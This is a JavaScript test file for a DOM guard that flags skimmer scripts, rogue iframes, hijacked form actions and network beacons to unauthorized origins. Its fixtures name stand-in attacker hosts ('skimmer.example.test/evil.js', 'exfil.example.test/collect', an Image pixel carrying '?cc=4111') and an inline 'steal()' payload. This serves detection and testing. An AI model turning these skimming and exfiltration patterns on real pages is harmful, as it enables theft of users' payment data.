import test from 'node:test';
import assert from 'node:assert/strict';
import { createDomGuard, inspectDomNode, inspectOutboundUrl } from './sentomaru-dom-guard.mjs';

test('inspectDomNode flags unauthorized script, iframe, and form action without reading values', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://cdn.example.test'] };

  assert.equal(inspectDomNode({ tagName: 'SCRIPT', src: 'https://cdn.example.test/app.js' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'SCRIPT', src: 'https://skimmer.example.test/evil.js' }, opts),
    { kind: 'unauthorized_script_origin', tag: 'SCRIPT', origin: 'https://skimmer.example.test' },
  );
  assert.deepEqual(
    inspectDomNode({ tagName: 'SCRIPT', src: '' }, opts),
    { kind: 'unauthorized_inline_script', tag: 'SCRIPT', origin: 'https://portal.example.test' },
  );
  assert.deepEqual(
    inspectDomNode({ tagName: 'FORM', action: 'https://evil-collector.example.test/steal', value: 'NEVER_READ' }, opts),
    { kind: 'unauthorized_form_action', tag: 'FORM', origin: 'https://evil-collector.example.test' },
  );
});

test('createDomGuard deduplicates violations and audits outbound URLs', () => {
  const observed = [];
  let callback = null;
  class FakeObserver {
    constructor(cb) { callback = cb; }
    observe() {}
    disconnect() { this.disconnected = true; }
  }

  const guard = createDomGuard({
    root: {},
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://api.example.test'],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  callback([
    { type: 'childList', addedNodes: [{ tagName: 'IFRAME', src: 'https://rogue.example.test/frame' }] },
    { type: 'childList', addedNodes: [{ tagName: 'IFRAME', src: 'https://rogue.example.test/frame' }] },
  ]);

  assert.equal(observed.length, 1);
  assert.equal(observed[0].kind, 'unauthorized_iframe_origin');

  const egress = guard.auditUrl('https://exfil.example.test/collect');
  assert.equal(egress.kind, 'unauthorized_egress_origin');
  assert.equal(inspectOutboundUrl('https://api.example.test/v1/ok', { allowedOrigins: ['https://api.example.test'] }), null);
  guard.stop();
});

test('inspectDomNode flags an unauthorized <link> href without reading values', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://cdn.example.test'] };
  assert.equal(inspectDomNode({ tagName: 'LINK', href: 'https://cdn.example.test/app.css' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'LINK', href: 'https://skimmer.example.test/exfil.css' }, opts),
    { kind: 'unauthorized_link_origin', tag: 'LINK', origin: 'https://skimmer.example.test' },
  );
});

// W-188 Finding 13: a nested <div><script src=evil></script></div> must not slip past; scanNode walks the whole inserted subtree.
test('createDomGuard catches a nested script inserted inside a wrapper element', () => {
  const observed = [];
  let callback = null;
  class FakeObserver { constructor(cb) { callback = cb; } observe() {} disconnect() {} }

  createDomGuard({
    root: {},
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: [],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  // The inserted node is a wrapper DIV; the skimmer <script> and a <form> live inside it (querySelectorAll returns the descendants).
  const wrapper = {
    tagName: 'DIV',
    querySelectorAll: (selector) => {
      assert.equal(selector, 'script,iframe,form,link,object,embed,button[formaction],input[formaction]');
      return [
        { tagName: 'SCRIPT', src: 'https://skimmer.example.test/evil.js' },
        { tagName: 'FORM', action: 'https://evil-collector.example.test/steal', value: 'NEVER_READ' },
      ];
    },
  };
  callback([{ type: 'childList', addedNodes: [wrapper] }]);

  const kinds = observed.map((v) => v.kind).sort();
  assert.deepEqual(kinds, ['unauthorized_form_action', 'unauthorized_script_origin']);
});

// W-188 Finding 13: the guard scans the DOM already present at start, not only later mutations.
test('createDomGuard performs an initial scan of the existing DOM on start', () => {
  const observed = [];
  class FakeObserver { observe() {} disconnect() {} }

  const root = {
    tagName: 'BODY',
    querySelectorAll: (selector) => {
      assert.equal(selector, 'script,iframe,form,link,object,embed,button[formaction],input[formaction]');
      return [{ tagName: 'SCRIPT', src: 'https://skimmer.example.test/already-here.js' }];
    },
  };
  createDomGuard({
    root,
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: [],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
  });

  assert.equal(observed.length, 1);
  assert.deepEqual(observed[0].kind, 'unauthorized_script_origin');
  assert.equal(observed[0].origin, 'https://skimmer.example.test');
});

// W-188 Finding 13: opt-in network watch audits fetch / sendBeacon / XHR destinations (origin only) and is fully restored on stop().
test('createDomGuard with watchNetwork audits fetch, sendBeacon and XHR and restores them on stop', () => {
  const observed = [];
  const originalFetch = () => 'fetch-result';
  const originalBeacon = () => true;
  class FakeXHR { open() { this.opened = true; } }
  const originalOpen = FakeXHR.prototype.open;
  const target = { fetch: originalFetch, navigator: { sendBeacon: originalBeacon }, XMLHttpRequest: FakeXHR };

  const guard = createDomGuard({
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://api.example.test'],
    onViolation: (v) => observed.push(v),
    watchNetwork: true,
    networkTarget: target,
  });

  assert.notEqual(target.fetch, originalFetch); // wrapped
  target.fetch('https://exfil-a.example.test/collect');
  target.navigator.sendBeacon('https://exfil-b.example.test/beacon', 'ignored-body');
  new target.XMLHttpRequest().open('POST', 'https://exfil-c.example.test/x');
  target.fetch('https://api.example.test/v1/ok'); // allowed: no violation

  const egress = observed.filter((v) => v.kind === 'unauthorized_egress_origin').map((v) => v.origin).sort();
  assert.deepEqual(egress, ['https://exfil-a.example.test', 'https://exfil-b.example.test', 'https://exfil-c.example.test']);

  guard.stop();
  assert.equal(target.fetch, originalFetch); // restored
  assert.equal(target.navigator.sendBeacon, originalBeacon);
  assert.equal(FakeXHR.prototype.open, originalOpen);
});

// 1.0.3, G1: `new Image().src = url` is a beacon that never enters the DOM. Its origin is audited and the setter is restored on stop().
test('watchNetwork audits Image src setter origin and restores it on stop', () => {
  const observed = [];
  class FakeImage {}
  let stored = '';
  Object.defineProperty(FakeImage.prototype, 'src', {
    configurable: true,
    enumerable: true,
    get() { return stored; },
    set(value) { stored = String(value); },
  });
  const originalDescriptor = Object.getOwnPropertyDescriptor(FakeImage.prototype, 'src');
  const target = { HTMLImageElement: FakeImage };

  const guard = createDomGuard({
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://cdn.example.test'],
    onViolation: (v) => observed.push(v),
    watchNetwork: true,
    networkTarget: target,
  });

  const img = new FakeImage();
  img.src = 'https://skimmer.example.test/pixel.gif?cc=4111';
  img.src = 'https://cdn.example.test/ok.gif';
  assert.equal(img.src, 'https://cdn.example.test/ok.gif'); // the original setter still runs
  const egress = observed.filter((v) => v.kind === 'unauthorized_egress_origin').map((v) => v.origin);
  assert.deepEqual(egress, ['https://skimmer.example.test']);

  guard.stop();
  assert.deepEqual(Object.getOwnPropertyDescriptor(FakeImage.prototype, 'src'), originalDescriptor);
});

// 1.0.3, G2: WebSocket and EventSource constructors audit the origin; the prototype is kept and the constructors are restored on stop().
test('watchNetwork audits WebSocket and EventSource origins and restores them', () => {
  const observed = [];
  class FakeWebSocket { constructor(url) { this.url = url; } }
  class FakeEventSource { constructor(url) { this.url = url; } }
  const target = { WebSocket: FakeWebSocket, EventSource: FakeEventSource };

  const guard = createDomGuard({
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: ['https://api.example.test'],
    onViolation: (v) => observed.push(v),
    watchNetwork: true,
    networkTarget: target,
  });

  const ws = new target.WebSocket('wss://exfil-ws.example.test/feed');
  const es = new target.EventSource('https://exfil-sse.example.test/stream');
  new target.EventSource('https://api.example.test/v1/events'); // allowed: no violation
  assert.equal(ws.url, 'wss://exfil-ws.example.test/feed'); // the real constructor still receives the URL
  assert.ok(ws instanceof FakeWebSocket);
  assert.ok(es instanceof FakeEventSource);

  const egress = observed.filter((v) => v.kind === 'unauthorized_egress_origin').map((v) => v.origin).sort();
  assert.deepEqual(egress, ['https://exfil-sse.example.test', 'wss://exfil-ws.example.test']);

  guard.stop();
  assert.equal(target.WebSocket, FakeWebSocket);
  assert.equal(target.EventSource, FakeEventSource);
});

// 1.0.3, G3: formaction on a nested button redirects the submission; it is caught by the subtree scan.
test('formaction on a nested button is caught', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://api.example.test'] };
  assert.equal(inspectDomNode({ tagName: 'BUTTON', formaction: 'https://api.example.test/pay' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'BUTTON', formaction: 'https://evil-collector.example.test/steal', value: 'NEVER_READ' }, opts),
    { kind: 'unauthorized_form_action', tag: 'BUTTON', origin: 'https://evil-collector.example.test' },
  );
  assert.deepEqual(
    inspectDomNode({ tagName: 'INPUT', formaction: 'https://evil-collector.example.test/steal' }, opts),
    { kind: 'unauthorized_form_action', tag: 'INPUT', origin: 'https://evil-collector.example.test' },
  );

  const observed = [];
  let callback = null;
  class FakeObserver { constructor(cb) { callback = cb; } observe() {} disconnect() {} }
  createDomGuard({ root: {}, selfOrigin: 'https://portal.example.test', allowedOrigins: [], onViolation: (v) => observed.push(v), MutationObserverImpl: FakeObserver });
  const wrapper = {
    tagName: 'DIV',
    querySelectorAll: () => [{ tagName: 'BUTTON', formaction: 'https://evil-collector.example.test/steal' }],
  };
  callback([{ type: 'childList', addedNodes: [wrapper] }]);
  assert.deepEqual(observed.map((v) => [v.kind, v.tag]), [['unauthorized_form_action', 'BUTTON']]);
});

// 1.0.3, G4: <object data> and <embed src> load resources from another origin.
test('object data and embed src are caught', () => {
  const opts = { selfOrigin: 'https://portal.example.test', allowedOrigins: ['https://cdn.example.test'] };
  assert.equal(inspectDomNode({ tagName: 'OBJECT', data: 'https://cdn.example.test/viewer.swf' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'OBJECT', data: 'https://skimmer.example.test/evil.swf' }, opts),
    { kind: 'unauthorized_object_origin', tag: 'OBJECT', origin: 'https://skimmer.example.test' },
  );
  assert.equal(inspectDomNode({ tagName: 'EMBED', src: 'https://cdn.example.test/player.swf' }, opts), null);
  assert.deepEqual(
    inspectDomNode({ tagName: 'EMBED', src: 'https://skimmer.example.test/evil.swf' }, opts),
    { kind: 'unauthorized_embed_origin', tag: 'EMBED', origin: 'https://skimmer.example.test' },
  );
});

// 1.0.3, G5: srcdoc is inline markup inside a frame; it is flagged unless inline scripts are allowed.
test('iframe srcdoc is flagged when inline is not allowed', () => {
  const node = { tagName: 'IFRAME', srcdoc: '<script>steal()</script>' };
  assert.deepEqual(
    inspectDomNode(node, { selfOrigin: 'https://portal.example.test', allowedOrigins: [] }),
    { kind: 'unauthorized_iframe_srcdoc', tag: 'IFRAME', origin: 'inline' },
  );
  assert.equal(inspectDomNode(node, { selfOrigin: 'https://portal.example.test', allowInlineScripts: true }), null);
  assert.equal(inspectDomNode({ tagName: 'IFRAME', src: 'https://portal.example.test/frame' }, { selfOrigin: 'https://portal.example.test' }), null);
});

// 1.0.3: LGPD. No violation carries a value, a path or a query, even when the URL has them.
test('no violation carries a value, path or query', () => {
  const observed = [];
  let callback = null;
  class FakeObserver { constructor(cb) { callback = cb; } observe() {} disconnect() {} }
  const guard = createDomGuard({
    root: {},
    selfOrigin: 'https://portal.example.test',
    allowedOrigins: [],
    onViolation: (v) => observed.push(v),
    MutationObserverImpl: FakeObserver,
    watchNetwork: true,
    networkTarget: {},
  });
  callback([
    { type: 'childList', addedNodes: [{ tagName: 'SCRIPT', src: 'https://skimmer.example.test/coleta?cc=4111' }] },
    { type: 'childList', addedNodes: [{ tagName: 'BUTTON', formaction: 'https://collector.example.test/coleta?cc=4111', value: 'NEVER_READ' }] },
    { type: 'childList', addedNodes: [{ tagName: 'OBJECT', data: 'https://objects.example.test/coleta/4111?cc=4111' }] },
  ]);
  guard.auditUrl('https://exfil.example.test/coleta?cc=4111');
  guard.auditUrl('data:image/gif;base64,R0lGOD');
  guard.stop();

  assert.equal(observed.length, 4);
  const dump = JSON.stringify(observed);
  assert.ok(!dump.includes('4111'), dump);
  assert.ok(!dump.includes('coleta'), dump);
  assert.ok(!dump.includes('?'), dump);
  assert.ok(!dump.includes('NEVER_READ'), dump);
});
